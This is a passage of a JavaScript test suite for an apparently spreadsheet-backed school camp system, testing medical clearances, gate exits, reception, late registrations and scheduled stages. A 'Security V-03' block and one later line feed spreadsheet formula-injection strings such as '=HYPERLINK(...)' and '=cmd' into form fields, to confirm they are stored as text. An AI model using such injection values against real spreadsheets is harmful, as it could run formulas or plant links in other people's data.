 q=post({action:'medClearCreate',token:td,studentId:'3003',note:'حالة تحتاج متابعة خارج المخيم',clientId:'mc1'});assert(q.success&&q.id,'the doctor proposes a no-objection');
 const mid=q.id;
 q=post({action:'medClearCreate',token:td,studentId:'3003',note:'x',clientId:'mc1'});assert(q.success&&q.repeated,'retry is idempotent');
 q=post({action:'medClearCreate',token:td,studentId:'3003',note:'x',clientId:'mc2'});assert(!q.success&&q.code==='ALREADY_PENDING','one pending proposal per student');
 q=post({action:'gateList',token:tsc});assert(!q.waiting.some(x=>x.id==='3003'),'NOT visible to the gate until the secretariat approves');
 q=post({action:'medClearList',token:ts});assert(q.success&&q.pending>=1&&q.list[0].status==='pending'&&q.list[0].note.includes('متابعة'),'the secretariat sees it with the doctor\'s note');
 q=post({action:'medClearList',token:tsc});assert(!q.success,'the gate cannot read the clearances');
 q=post({action:'medClearApprove',token:td,id:mid,guardian:'والد 3003'});assert(!q.success,'the doctor cannot approve it himself');
 q=post({action:'medClearApprove',token:ts,id:mid,guardian:''});assert(!q.success,'the receiver name is required');
 q=post({action:'medClearApprove',token:ts,id:mid,guardian:'والد 3003'});assert(q.success&&q.withdrawalId,'the secretariat approves in one step');
 q=post({action:'gateList',token:tsc});const gx=q.waiting.find(x=>x.id==='3003');assert(gx&&gx.medical===true&&gx.guardian==='والد 3003','now the gate sees him, tagged medical');
 assert(!JSON.stringify(q).includes('متابعة')&&!JSON.stringify(q).includes('حالة تحتاج'),'the gate never sees the doctor\'s note');
 q=post({action:'medClearApprove',token:ts,id:mid,guardian:'آخر'});assert(!q.success&&q.code==='NOT_PENDING','cannot approve twice');
 q=post({action:'medClearList',token:td});assert(q.list.find(x=>x.id===mid).status==='approved'&&q.list.find(x=>x.id===mid).exit==='waiting'&&q.list.find(x=>x.id===mid).note.includes('متابعة'),'the doctor sees that it was approved, still waiting at the gate, with his note');
 q=post({action:'gateConfirm',token:tsc,id:gx.wid});assert(q.success,'the scout confirms the exit');
 q=post({action:'medClearList',token:td});assert(q.list.find(x=>x.id===mid).exit==='left'&&q.list.find(x=>x.id===mid).exitAt,'after the gate confirms, the doctor sees: left the camp');
 // returned to the doctor
 q=post({action:'medClearCreate',token:td,studentId:'3004',note:'محتمل',clientId:'mc3'});const mid2=q.id;
 q=post({action:'medClearReturn',token:ts,id:mid2,reason:''});assert(!q.success,'a reason is required to return it');
 q=post({action:'medClearReturn',token:ts,id:mid2,reason:'نحتاج تقريرًا مكتوبًا'});assert(q.success,'returned to the doctor with a reason');
 q=post({action:'medClearList',token:td});assert(q.list.find(x=>x.id===mid2).status==='returned'&&q.list.find(x=>x.id===mid2).returnReason.includes('تقرير'),'the doctor sees the reason');
 // ---- Security V-03: the reason typed when returning to the doctor is stored as TEXT (never a formula); normal text is unchanged
 { const inputs=['=1+1','=HYPERLINK("https://example.invalid","x")','+123','-123','@SUM(A1:A2)','نحتاج تقريرًا مكتوبًا + صورة الوصفة'];
   const MC=()=>book.MedClearances.rows, mh=()=>MC()[0];
   inputs.forEach((txt,n)=>{ FORMULAS.length=0;
     const c=post({action:'medClearCreate',token:td,studentId:'3004',note:'v03',clientId:'v03-c'+n});assert(c.success,'(V-03 setup: a new proposal for 3004)');
     const r3=post({action:'medClearReturn',token:ts,id:c.id,reason:txt});assert(r3.success,'(V-03 setup: returned)');
     const row=MC().find(x=>x[mh().indexOf('Id')]===c.id), cell=row[mh().indexOf('ReturnReason')];
     assert(FORMULAS.length===0,'V-03: «'+txt+'» is not written to the sheet as a formula');
     assert(cell===txt,'V-03: the sheet keeps exactly the typed text «'+txt+'»');
     const back=post({action:'medClearList',token:td}).list.find(x=>x.id===c.id);assert(back&&back.returnReason===txt,'V-03: the doctor reads back the same text «'+txt+'»');
   }); }
 q=post({action:'gateList',token:tsc});assert(!q.waiting.some(x=>x.id==='3004'),'a returned proposal never reaches the gate');
 assert(book.AuditLog.rows.some(x=>x[2]==='MED_CLEARANCE_APPROVED')&&book.AuditLog.rows.some(x=>x[2]==='MED_CLEARANCE_RETURNED'),'audit: approved and returned are logged');
 // birth date column (any header that mentions it): the doctor gets the date and the age; nobody else gets the date
 {const hd=book.Bus.rows[0];hd.push('Student Date of Birth');const row=book.Bus.rows.find(x=>x[3]==='3003');while(row.length<hd.length-1)row.push('');row.push('17/05/2012');for(const k of Object.keys(cache))delete cache[k];
  const mi=post({action:'medInfo',token:td,studentId:'3003'});assert(mi.success&&mi.dob==='2012-05-17'&&/^\d+$/.test(mi.age),'doctor: birth date and age from a differently named column');
  const mf=post({action:'medFind',token:td,q:'3003'});assert(mf.results[0].age===mi.age&&!JSON.stringify(mf).includes('2012-05-17'),'search shows the age, not the date');
  const rs=post({action:'roster',token:post({action:'login',username:'sup1',password:'p1-12345'}).token});assert(!JSON.stringify(rs).includes('2012-05-17'),'supervisors never receive a birth date');
  hd.pop();row.pop();for(const k of Object.keys(cache))delete cache[k];}
 // a late student with a birth date: the doctor sees it; a wrong date is refused
 {let w=post({action:'studentAdd',token:T,name:'طالب جديد بتاريخ ميلاد',cls:'6',dob:'2012-13-45',clientId:'dobx1'});assert(!w.success&&w.code==='BAD_DOB','an unreadable birth date is refused');
  w=post({action:'studentAdd',token:T,name:'طالب جديد بتاريخ ميلاد',cls:'6',dob:'2012-05-17',clientId:'dobx2'});assert(w.success,'a late student with a birth date is added');
  const mi=post({action:'medInfo',token:td,studentId:w.id});assert(mi.success&&mi.dob==='2012-05-17'&&/^\d+$/.test(mi.age),'the doctor sees his birth date and age');
  book.ExtraStudents.rows.length=1;for(const k of Object.keys(cache))delete cache[k];}
 book.Bus.rows.splice(book.Bus.rows.length-2,2);for(const k of Object.keys(cache))delete cache[k];}
// items not returned: the gate is blocked
post({action:'withdrawStart',token:ts,studentId:'3002',guardian:'والد',reason:'سبب'});
post({action:'custodyRecord',token:ts,studentId:'3002',item:'phone',op:'receive',tag:'G-1'});
{const l=post({action:'gateList',token:tsc}).waiting.find(x=>x.id==='3002');r=post({action:'gateConfirm',token:tsc,id:l.wid});assert(!r.success&&r.code==='ITEMS_NOT_RETURNED','gate cannot let him out while his phone is still in custody');}
r=post({action:'createCase',token:tsc,type:'student',text:'الاسم لا يطابق المستلِم',studentId:'3002'});assert(r.success,'scout can report a problem to the administration');
r=post({action:'custodySummary',token:tsc});assert(!r.success,'scout has no access to custody data');
// ---- reception: late registrations added by hand, and students who arrive WITH their guardian (not by bus)
{post({action:'createUser',token:T,username:'recp',password:'prc-12345',fullName:'الاستقبال',role:'supervisor',permissions:['reception'],committees:[]});
 post({action:'createUser',token:T,username:'newst',password:'pns-12345',fullName:'السكرتارية',role:'supervisor',permissions:['addstudent'],committees:[]});
 post({action:'createUser',token:T,username:'busadd',password:'pba-12345',fullName:'مشرف باص',role:'supervisor',assignedBus:'1',permissions:['checkin','addstudent'],committees:[]});
 const tn1=post({action:'login',username:'newst',password:'pns-12345'}).token,tbus=post({action:'login',username:'busadd',password:'pba-12345'}).token;
 const tr1=post({action:'login',username:'recp',password:'prc-12345'}).token,tb1=post({action:'login',username:'sup1',password:'p1-12345'}).token;
 for(const a of ['receptionFind','receptionList','studentAdd','studentAddList','receptionArrive','receptionUndo'])assert(!post({action:a,token:tb1,q:'x',name:'طالب جديد',studentId:'1002',guardian:'ولي أمر'}).success,'supervisor cannot use '+a);
 assert(!post({action:'studentAdd',token:tr1,name:'طالب جديد تماما',cls:'6'}).success,'the arrival desk (reception) cannot add students');
 assert(!post({action:'studentAdd',token:tbus,name:'طالب جديد تماما',cls:'6'}).success&&!post({action:'studentAddList',token:tbus}).success,'a bus supervisor is refused even if the permission was ticked');
 assert(post({action:'studentAddList',token:tn1}).success,'the new-student screen lists for its permission');
 let q=post({action:'studentAdd',token:tn1,name:'سالم متأخر',cls:'6',team:'zzz',bus:'1'});assert(!q.success&&q.code==='BAD_REQUEST','unknown team rejected');
 q=post({action:'studentAdd',token:tn1,name:'طالب باص وهمي',cls:'6',bus:'99',clientId:'adbus'});assert(!q.success&&q.code==='BAD_REQUEST'&&!book.ExtraStudents.rows.some(x=>x[1]==='طالب باص وهمي'),'a bus that does not exist is refused by the server');
 q=post({action:'studentAdd',token:tn1,name:'طالب باص وهمي',cls:'6',bus:'99',clientId:'adbus'});assert(!q.success&&q.code==='BAD_REQUEST','retrying the refused request is still refused (nothing was added)');
 q=post({action:'studentAdd',token:tn1,name:'ab'});assert(!q.success,'a full name is required');
 q=post({action:'studentAdd',token:tn1,name:'طالب بلا صف'});assert(!q.success&&q.code==='BAD_REQUEST'&&!(book.ExtraStudents&&book.ExtraStudents.rows.some(x=>x[1]==='طالب بلا صف')),'the class is required');
 q=post({action:'studentAdd',token:tn1,name:'سالم متأخر',cls:'6',team:'أزرق',bus:'1',shirt:'xl',note:'سجّل قبل المخيم بيومين',clientId:'ad1'});assert(q.success&&q.id==='X1','late student added with an automatic id (X1)');const nid=q.id;
 q=post({action:'studentAdd',token:tn1,name:'سالم متأخر',cls:'6',clientId:'ad1'});assert(q.success&&q.repeated&&q.id===nid,'same request twice adds him once');
 q=post({action:'studentAdd',token:tn1,name:'أحمد الجديد',cls:'5',bus:'2',trip:'1',foodAllergy:'فول سوداني',medical:'ربو',bags:2,clientId:'ad4'});assert(q.success&&q.id==='X2','second late student gets X2');
 // STRICT: a student is never added twice, whatever the reason (no override at all)
 q=post({action:'studentAdd',token:tn1,name:'سالم متأخر',cls:'6',clientId:'ad5'});assert(!q.success&&q.code==='DUPLICATE_NAME'&&q.existing.id==='X1','same name is refused and points to the existing student');
 q=post({action:'studentAdd',token:tn1,name:'سالم متأخر',cls:'6',clientId:'ad5b',confirmDuplicate:true});assert(!q.success&&q.code==='DUPLICATE_NAME','no override: confirmDuplicate does nothing');
 for(const [nm,why] of [['سَالِم  متأخر','diacritics and extra spaces'],['متأخر سالم','same words, other order'],['سالم متاخر','spelling variant (hamza)'],['سالم متأخرر','one-letter typo']]){q=post({action:'studentAdd',token:tn1,name:nm,cls:'6',clientId:'adx'+nm.length});assert(!q.success&&q.code==='DUPLICATE_NAME','refused: '+why);}
 q=post({action:'studentAdd',token:tn1,name:'احمد الجديد',cls:'5',clientId:'adx9'});assert(!q.success&&q.code==='DUPLICATE_NAME','a hand-added student also blocks his twin (alef spelling)');
 {const stu=post({action:'receptionFind',token:tr1,q:'1002'}).results[0];q=post({action:'studentAdd',token:tn1,name:stu.name,cls:'6',clientId:'adx10'});assert(!q.success&&q.code==='DUPLICATE_NAME'&&q.existing.id===stu.id,'a registration-sheet student cannot be added again');}
 {const n0=book.ExtraStudents.rows.length;for(let i=0;i<3;i++)post({action:'studentAdd',token:tn1,name:'سالم متأخر',cls:'6',clientId:'adr'+i});assert(book.ExtraStudents.rows.length===n0,'nothing was written by the refused attempts');}
 q=post({action:'studentAdd',token:tn1,name:'سالم متأخر الحارثي',cls:'6',clientId:'ad6'});assert(q.success&&q.id==='X3','a clearly different name (extra family name) is accepted');
 {const row=book.ExtraStudents.rows.find(x=>x[0]==='X2');assert(row&&row[11]==='نعم'&&row[12]==='فول سوداني'&&row[13]==='ربو'&&row[14]===2,'trip, food allergy, medical and bags are stored for the new student');
  const nut=post({action:'nutritionSummary',token:T});assert(JSON.stringify(nut).indexOf('فول سوداني')!==-1||nut.success===false,'his allergy reaches the nutrition data');}
 const rost=post({action:'roster',token:tb1});assert(rost.students.some(x=>x.id==='X1'&&x.state==='none'),'the late student appears in his bus roster');
 q=post({action:'receptionFind',token:tr1,q:'متأخر'});assert(q.results.some(x=>x.id==='X1'&&x.manual===true&&x.arrival===''),'reception search finds him');
 assert(post({action:'shirtFind',token:T,q:'X1'}).results.some(x=>x.id==='X1'&&x.size==='XL'),'his shirt size reaches the shirts screen');
 q=post({action:'reportData',token:T,report:'busAttendance',filters:{bus:'1'}});assert(q.rows.some(x=>x.id==='X1'),'and the attendance sheet');
 for(const id of ['busAttendance','exits','shirtsPending','studentSheet']){const c=post({action:'reportData',token:T,report:id,filters:{}}).columns;assert(c[0].key==='tid'&&!c.some(k=>k.key==='id'),'the teaching number, not the platform number, is a column of '+id);}
 // arrives with his guardian
 q=post({action:'receptionArrive',token:tr1,studentId:'X1',guardian:'',clientId:'ar0'});assert(!q.success&&q.code==='BAD_REQUEST','guardian name is required');
 q=post({action:'receptionArrive',token:tr1,studentId:'X1',guardian:'محمد سالم',relation:'father',clientId:'ar1'});assert(q.success&&q.student.via==='guardian'&&q.student.state==='boarded','arrival with the guardian recorded');
 q=post({action:'receptionArrive',token:tr1,studentId:'X1',guardian:'محمد سالم',relation:'father',clientId:'ar1'});assert(q.success&&q.repeated,'retry is idempotent');
 q=post({action:'receptionArrive',token:tr1,studentId:'X1',guardian:'آخر',clientId:'ar2'});assert(!q.success&&q.code==='DUPLICATE'&&q.via==='guardian','second arrival refused, says he came with the guardian');
 q=post({action:'scan',token:tb1,studentId:'X1',op:'board',clientId:'ar3'});assert(!q.success&&q.code==='DUPLICATE','the bus supervisor cannot board him again');
 const r2=post({action:'roster',token:tb1}).students.find(x=>x.id==='X1');assert(r2.state==='boarded'&&r2.via==='guardian','bus supervisor sees: arrived with guardian (not missing)');
 const bs=post({action:'busState',token:tb1});assert(!bs.missing.some(x=>x.id==='X1'),'not in the missing list of the bus');
 q=post({action:'roundSave',token:tb1,phase:'depart',absent:[],clientId:'rdg'});assert(q.success&&q.total===post({action:'roster',token:tb1}).students.filter(x=>x.state==='boarded'&&!x.via).length,'the verification round does not expect him on the bus');
 const rep=post({action:'reportData',token:T,report:'busAttendance',filters:{bus:'1'}}).rows.find(x=>x.id==='X1');assert(rep.state==='حضر مع ولي الأمر','report says: came with guardian');
 q=post({action:'receptionList',token:tr1});const ar=q.arrivals.find(x=>x.id==='X1');assert(ar&&ar.guardian==='محمد سالم'&&ar.relation==='father'&&q.added===undefined,'arrival list shows the guardian (the add lists moved to the new-student screen)');
 {const l2=post({action:'studentAddList',token:tn1});assert(l2.added.some(x=>x.id==='X1')&&l2.teams.length>0&&l2.classes.length>0,'new-student screen lists the added students and the choices');}
 assert(!JSON.stringify(q).includes('9999000'),'no phone numbers on the reception screen');
 {const la=post({action:'leaderAll',token:T});assert(la.summary.perBus.some(x=>x.bus==='1'&&x.guardian>=1),'leader: the bus row counts who came with the guardian');
  assert(la.extra.feed.some(f=>f.via==='guardian'&&f.action==='board'),'leader feed marks the guardian arrival');}
 q=post({action:'receptionUndo',token:tr1,studentId:'X1'});assert(q.success,'arrival can be undone');
 q=post({action:'receptionUndo',token:tr1,studentId:'X1'});assert(!q.success&&q.code==='NOTHING_TO_UNDO','nothing left to undo');
 {const tb2=post({action:'login',username:'sup2',password:'p2-12345'}).token;post({action:'scan',token:tb2,studentId:'X2',op:'board',clientId:'bx2'});
  q=post({action:'receptionUndo',token:tr1,studentId:'X2'});assert(!q.success&&q.code==='NOTHING_TO_UNDO','a bus boarding cannot be undone from reception');
  q=post({action:'receptionArrive',token:tr1,studentId:'X2',guardian:'ولي أمر'});assert(!q.success&&q.code==='DUPLICATE'&&q.via==='bus','a student already on the bus is not re-registered');}
 q=post({action:'receptionArrive',token:tr1,studentId:'9999',guardian:'ولي أمر'});assert(!q.success&&q.code==='NOT_FOUND','unknown student');
 FORMULAS.length=0;post({action:'studentAdd',token:tn1,name:'=HYPERLINK("x")',cls:'=1',clientId:'adf'});post({action:'receptionArrive',token:tr1,studentId:'X2',guardian:'=cmd',clientId:'arf'});assert(FORMULAS.length===0,'no formula can be injected through the reception forms');
 assert(book.AuditLog.rows.some(x=>x[2]==='STUDENT_ADDED')&&book.AuditLog.rows.some(x=>x[2]==='RECEPTION_ARRIVAL'),'audit: reception');}
// ---- a supervisor sees only his own reports and their status
{post({action:'createCase',token:t1,type:'other',text:'بلاغ المشرف الأول',clientId:'mc1'});post({action:'createCase',token:t2,type:'other',text:'بلاغ المشرف الثاني',clientId:'mc2'});
 let q=post({action:'myCases',token:t1});assert(q.success&&q.cases.length>=1&&q.cases.every(c=>/الأول/.test(c.text)||c.text.length>0)&&!q.cases.some(c=>/الثاني/.test(c.text)),'myCases: a supervisor sees his own reports only');
 const cid=q.cases.find(c=>/الأول/.test(c.text)).id;post({action:'updateCase',token:tl,id:cid,status:'ack'});q=post({action:'myCases',token:t1});assert(q.cases.find(c=>c.id===cid).status==='ack','myCases: he sees the status the leader gave (تم الاطلاع)');
 assert(!post({action:'myCases',token:tl}).success,'myCases: only for check-in accounts');}
// ---- sheet check
{const H=book.Bus.rows[0],mk=(id,bus)=>{const w=H.map(()=>'');w[H.indexOf('Student ID')]=id;w[H.indexOf('Name')]='طالب '+id;w[H.indexOf('Bus number')]=bus;w[H.indexOf('Class')]='8';return w;};
 book.Bus.rows.push(mk('8801','ولي الأمر'));for(const k of Object.keys(cache))delete cache[k];
 let c=post({action:'checkStudentSheet',token:T});assert(c.report.ok&&c.report.notes.some(n=>n.includes('مع ولي الأمر')&&n.includes('1'))&&!c.report.perBus['ولي الأمر'],'«ولي الأمر» in the bus cell: no bus on purpose, a note and not a problem');
 book.Bus.rows.push(mk('8802',''));for(const k of Object.keys(cache))delete cache[k];
 c=post({action:'checkStudentSheet',token:T});assert(!c.report.ok&&c.report.problems.some(n=>n.includes('8802')&&!n.includes('8801')),'an EMPTY bus cell is still reported as a mistake');
 book.Bus.rows.pop();book.Bus.rows.pop();for(const k of Object.keys(cache))delete cache[k];}
r=post({action:'checkStudentSheet',token:T});assert(r.success&&r.report.ok&&r.report.total>=10,'student sheet check passes; students added by hand without a bus are not flagged');
// ================= STAGES (مراحل المخيم): each stage has a date + time window; the scan follows the clock =================
{
run('Object.keys(SHEET_MEMO_).forEach(function(k){delete SHEET_MEMO_[k];})');
book.Scans.rows.length=1;if(book.ExtraStudents)book.ExtraStudents.rows.length=1;
run('SETUP_createStages')();
const SH=book.Stages.rows[0], srow=id=>book.Stages.rows.find(x=>x[0]===id), scol=n=>SH.indexOf(n);
assert(book.Scans.rows[0].includes('StageId'),'SETUP adds the StageId column to Scans');
assert(book.Stages.rows.length===7&&SH.includes('Date')&&SH.includes('From')&&SH.includes('To'),'SETUP creates the Stages tab: six stages with Date / From / To');
assert(srow('S1')[scol('Date')]==='2026-12-30'&&srow('S1')[scol('From')]==='14:00'&&srow('S1')[scol('To')]==='20:00'&&srow('S3')[scol('TripOnly')]===true,'seed windows are TEXT (no date/time conversion) and match the plan');
{const x=run('readStages_()');assert(x[0].startMs===Date.UTC(2026,11,30,10,0)&&x[0].endMs===Date.UTC(2026,11,30,16,0),'times are Muscat time (14:00 Muscat = 10:00 UTC)');
 assert(x[5].startMs===Date.UTC(2027,0,2,13,30)&&x[5].endMs===Date.UTC(2027,0,2,17,0),'S6: 17:30 – 21:00 on 2 Jan');}
// an old Stages tab (made before the windows existed) is completed, and nothing the owner edited is overwritten
srow('S2')[scol('Date')]='2030-01-01';srow('S1')[scol('From')]='';delete cache.stages_v2;run('SETUP_createStages')();
assert(srow('S1')[scol('From')]==='14:00'&&srow('S2')[scol('Date')]==='2030-01-01','SETUP again: fills what is missing, never overwrites an edited window');
srow('S2')[scol('Date')]='2027-01-01';delete cache.stages_v2;
// reading the cells: text, real dates / times (if Sheets converted them), numbers, Arabic digits, a window past midnight
assert(JSON.stringify(run('parseStageDate_(new Date(2026,11,30))'))==='{"y":2026,"m":12,"d":30}'&&run('parseStageTime_(new Date(1899,11,30,14,0))')===840&&run('parseStageTime_(0.5833333)')===840&&run('parseStageTime_("١٤:٠٠")')===840&&run('parseStageTime_("25:00")')===null&&run('parseStageDate_("30/12/2026")')===null,'date / time cells are read whatever form Sheets keeps them in');
const HR=3600e3, mus=ms=>new Date(ms+4*HR).toISOString();
function win(id,a,b){const t=Date.now(),s0=mus(t+a),e0=mus(t+b),r=srow(id);r[scol('Date')]=s0.slice(0,10);r[scol('From')]=s0.slice(11,16);r[scol('To')]=e0.slice(11,16);delete cache.stages_v2;}
function allPast(){['S1','S2','S3','S4','S5','S6'].forEach(i=>win(i,-30*HR,-29*HR));}
{const r0=srow('S1');r0[scol('Date')]='2030-05-05';r0[scol('From')]='22:00';r0[scol('To')]='02:00';delete cache.stages_v2;const x=run('readStages_()')[0];assert(x.endMs-x.startMs===4*HR,'a window past midnight (22:00 – 02:00) lasts 4 hours');}
srow('S1')[scol('Date')]='2026-12-30';srow('S1')[scol('From')]='14:00';srow('S1')[scol('To')]='20:00';delete cache.stages_v2;
book.Bus=mkSheet([['Class','Name','Bus number','Student ID','Team name','Contact number','رحلة'],
 ['7','ط7001','1','7001','أزرق','99990101','نعم'],['10','ط7002','1','7002','أزرق','99990102','نعم'],['11','ط7003','2','7003','أحمر','99990103',''],
 ['5','ط7004','1','7004','أخضر','99990104',''],['الصف السابع','ط7005','2','7005','أحمر','99990105',''],['٨','ط7006','1','7006','أزرق','99990106',''],
 ['9','ط7007','1','7007','أزرق','99990107',''],['8','ط7008','2','7008','أحمر','99990108',''],['9','ط7009','1','7009','أخضر','99990109','']]);
for(const k of Object.keys(cache))delete cache[k];
post({action:'updateUserAccess',token:T,targetUsername:'sup1',permissions:['checkin'],committees:[]});post({action:'updateUserAccess',token:T,targetUsername:'sup2',permissions:['checkin'],committees:[]});
post({action:'createUser',token:T,username:'stgsec',password:'sec-12345',fullName:'سكرتارية المراحل',role:'supervisor',permissions:['stages'],committees:[]});
const tsec=post({action:'login',username:'stgsec',password:'sec-12345'}).token;
const st=(id)=>post({action:'roster',token:T,bus:['7003','7005','7008'].includes(id)?'2':'1'}).students.find(x=>x.id===id).state;
assert(run('gradeOf_("٨")')===8&&run('gradeOf_("الصف الحادي عشر")')===11&&run('gradeOf_("Grade 10")')===10&&run('gradeOf_("")')===null,'grade read from digits / Arabic digits / words');
assert(JSON.stringify(run('parseGrades_(new Date(2026,6,11))'))==='[7,8,9,10,11]'&&JSON.stringify(run('parseGrades_("4، 5، 6")'))==='[4,5,6]'&&JSON.stringify(run("parseGrades_(\"'7-11\")"))==='[7,8,9,10,11]','grades: range, list, a range Sheets turned into a date, a stray apostrophe');
// ---- no stage is open now (the real windows are in December): nothing is recorded, the supervisor is told what comes next for HIM
let r=post({action:'scan',token:t1,studentId:'7001',op:'board',clientId:'s0'});assert(!r.success&&r.code==='NO_STAGE'&&/وصول 7-11/.test(r.error)&&/14:00/.test(r.error),'no open stage: refused, and the next stage of this student is named (with its time)');
assert(book.Scans.rows.length===1,'nothing written while no stage is open');
r=post({action:'roster',token:t1});assert(r.stages===true&&r.stage===null&&r.openStages.length===0&&r.next&&r.next.id==='S1'&&r.next.time==='14:00 – 20:00','roster: nothing open now, shows the next stage and its window');
// ---- S1 open (by the clock): 7-11 arrival
win('S1',-HR,HR);
r=post({action:'roster',token:t1});assert(r.allStages.length===6&&r.allStages[0].startMs>0&&r.students.find(x=>x.id==='7001').stagesOk.join()==='S1,S3,S5,S6'&&r.students.find(x=>x.id==='7004').stagesOk.join()==='S2,S4','roster gives the phone every window (ms) and, per student, the stages that include him');
r=post({action:'lookup',token:t1,q:'7003'});assert(r.results[0].stagesOk.join()==='S1,S6','lookup (other buses) also says which stages include the student');
r=post({action:'roster',token:t1});assert(r.stage&&r.stage.id==='S1'&&r.stage.status==='live'&&r.stage.who==='الصفوف 7-11'&&r.mine.total===5&&r.mine.done===0,'roster: the stage open now, who is accepted, his share (bus 1, grades 7-11)');
assert(r.students.find(x=>x.id==='7004').inStage===false&&r.students.find(x=>x.id==='7001').inStage===true,'roster marks who belongs to the stage');
r=post({action:'scan',token:t1,studentId:'7004',op:'board'});assert(!r.success&&r.code==='NOT_IN_STAGE'&&/وصول 7-11/.test(r.error),'grade 5 refused during the 7-11 arrival (and nothing is recorded)');
r=post({action:'scan',token:t1,studentId:'7001',op:'board',clientId:'s1'});assert(r.success&&r.student.state==='boarded'&&r.stage.id==='S1'&&r.mine.done===1,'grade 7 arrives (bus 1)');
{const row=book.Scans.rows[book.Scans.rows.length-1];assert(row[2]==='board'&&row[book.Scans.rows[0].indexOf('StageId')]==='S1','the row carries its stage');}
r=post({action:'scan',token:t1,studentId:'7001',op:'board',clientId:'s1b'});assert(!r.success&&r.code==='DUPLICATE','same stage twice = duplicate');
r=post({action:'scan',token:t1,studentId:'7003',op:'board'});assert(!r.success&&r.code==='OTHER_BUS','arrival: only his own bus');
r=post({action:'scan',token:t2,studentId:'7003',op:'board'});assert(r.success,'bus 2 supervisor records his student');
r=post({action:'scan',token:t2,studentId:'7005',op:'board'});assert(r.success,'"الصف السابع" counts as grade 7');
r=post({action:'scan',token:t1,studentId:'7006',op:'board'});assert(r.success,'"٨" counts as grade 8');
r=post({action:'stages',token:tsec});const s1=r.stages.find(x=>x.id==='S1');
assert(r.enabled&&r.stages.length===6&&s1.status==='live'&&s1.expected===8&&s1.done===4&&s1.remaining.length===4&&s1.remaining.some(x=>x.id==='7002'),'board: S1 live, 4/8 done, the 4 missing named');
assert(r.stages.find(x=>x.id==='S2').status==='next'&&!JSON.stringify(r).includes('9999'),'board: other stages "next"; no phone numbers');
r=post({action:'stages',token:t1});assert(!r.success,'a supervisor cannot read the board');
r=post({action:'stageStart',token:tsec,stageId:'S1'});assert(!r.success,'there is no start / end by hand any more');
// ---- the supervisor CHOOSES the stage (stageId): the clock is not checked, only whether the student belongs to it
r=post({action:'scan',token:t1,studentId:'7004',op:'board',stageId:'S1',clientId:'c1'});assert(!r.success&&r.code==='NOT_IN_STAGE'&&/وصول 7-11/.test(r.error),'chosen stage: a grade-5 student is refused by S1');
r=post({action:'scan',token:t1,studentId:'7004',op:'board',stageId:'S9',clientId:'c2'});assert(!r.success&&r.code==='NO_STAGE','chosen stage: an unknown stage is refused');
r=post({action:'scan',token:t1,studentId:'7004',op:'board',stageId:'S2',clientId:'c3'});assert(r.success&&r.stage.id==='S2'&&r.student.state==='boarded','chosen stage: S2 (4-6 arrival) is NOT open by the clock, yet a grade-5 student is recorded in it');
{const row=book.Scans.rows[book.Scans.rows.length-1];assert(row[book.Scans.rows[0].indexOf('StageId')]==='S2','... the row carries the chosen stage');}
r=post({action:'roster',token:t1});assert(r.mineByStage.S1.total===5&&r.mineByStage.S2.total===1&&r.mineByStage.S2.done===1&&r.students.find(x=>x.id==='7004').stagesDone.join()==='S2','roster: share per stage + the stages each student is already recorded in');
r=post({action:'scan',token:t1,studentId:'7004',op:'undo'});assert(r.success&&r.student.state==='none','... undone');
// ---- Direct Arrival (reception) follows the chosen stage: counts, the pending list, the stage on the row
post({action:'createUser',token:T,username:'rcs',password:'rcs-12345',fullName:'الوصول المباشر',role:'supervisor',permissions:['reception'],committees:[]});
{const tr=post({action:'login',username:'rcs',password:'rcs-12345'}).token;
 r=post({action:'receptionList',token:tr,stageId:'S1'});assert(r.success&&r.stages.length>0&&r.stages.every(x=>x.dir==='in')&&r.stage.id==='S1','reception lists only arrival-type stages and the chosen one');
 assert(r.count.expected===8&&r.count.present===4&&r.count.direct===0&&r.count.bus===4&&r.count.pending===4&&r.pending.length===4&&r.pending.some(x=>x.id==='7002')&&!JSON.stringify(r).includes('9999'),'counts: 4 by bus + 0 direct = 4 present of 8; the 4 missing are named; no phones');
 r=post({action:'receptionArrive',token:tr,studentId:'7002',guardian:'سالم أحمد',relation:'عم',stageId:'S1',clientId:'rd1'});assert(r.success,'direct arrival in S1');
 {const row=book.Scans.rows[book.Scans.rows.length-1];assert(row[book.Scans.rows[0].indexOf('StageId')]==='S1'&&row[5]==='guardian','the row carries the stage and "guardian"');}
 r=post({action:'receptionList',token:tr,stageId:'S1'});assert(r.count.direct===1&&r.count.bus===4&&r.count.present===5&&r.count.pending===3&&!r.pending.some(x=>x.id==='7002')&&r.arrivals.length===1&&r.arrivals[0].relation==='عم','bus 4 + direct 1 = 5 present; he leaves the pending list');
 r=post({action:'receptionArrive',token:tr,studentId:'7002',guardian:'سالم أحمد',stageId:'S1',clientId:'rd2'});assert(!r.success&&r.code==='DUPLICATE'&&r.via==='guardian','the same stage twice is refused');
 r=post({action:'receptionArrive',token:tr,studentId:'7001',guardian:'سالم أحمد',stageId:'S1',clientId:'rd3'});assert(!r.success&&r.code==='DUPLICATE'&&r.via==='bus','a student who already boarded the bus is refused (says "bus")');
 r=post({action:'receptionArrive',token:tr,studentId:'7004',guardian:'سالم أحمد',stageId:'S1',clientId:'rd4'});assert(!r.success&&r.code==='NOT_IN_STAGE','a student outside the stage grades is refused');
 r=post({action:'receptionArrive',token:tr,studentId:'7003',guardian:'سالم أحمد',stageId:'S3',clientId:'rd5'});assert(!r.success&&r.code==='NO_STAGE','an exit/trip stage cannot be chosen here');
 r=post({action:'receptionUndo',token:tr,studentId:'7002'});assert(r.success,'undo the direct arrival');
 r=post({action:'receptionList',token:tr,stageId:'S1'});assert(r.count.direct===0&&r.count.present===4&&r.pending.some(x=>x.id==='7002')&&r.arrivals.length===0,'after undo he is pending again and the counts are back');
 r=post({action:'receptionArrive',token:tr,studentId:'7002',guardian:'سالم أحمد',stageId:'S1',clientId:'rd6'});assert(r.success,'and he can be registered again');
 r=post({action:'stages',token:tsec});assert(r.stages.find(x=>x.id==='S1').done===5,'the secretariat board counts the direct arrival too');
 r=post({action:'scan',token:t1,studentId:'7002',op:'undo'});
 post({action:'receptionUndo',token:tr,studentId:'7002'});}
// ---- the leader summary: by bus + direct = present; every student counted once; a no-bus student is not a "bus"
{post({action:'receptionArrive',token:post({action:'login',username:'rcs',password:'rcs-12345'}).token,studentId:'7002',guardian:'سالم أحمد',stageId:'S1',clientId:'ls1'});
 const ls=post({action:'leaderSummary',token:T});assert(ls.success&&ls.direct===1&&ls.viaBus===ls.boarded-1&&ls.boarded>=5,'leader summary: direct 1, by bus + direct = present');
 assert(ls.perBus.every(b=>b.bus!==''),'a student with no bus is not listed as a bus');
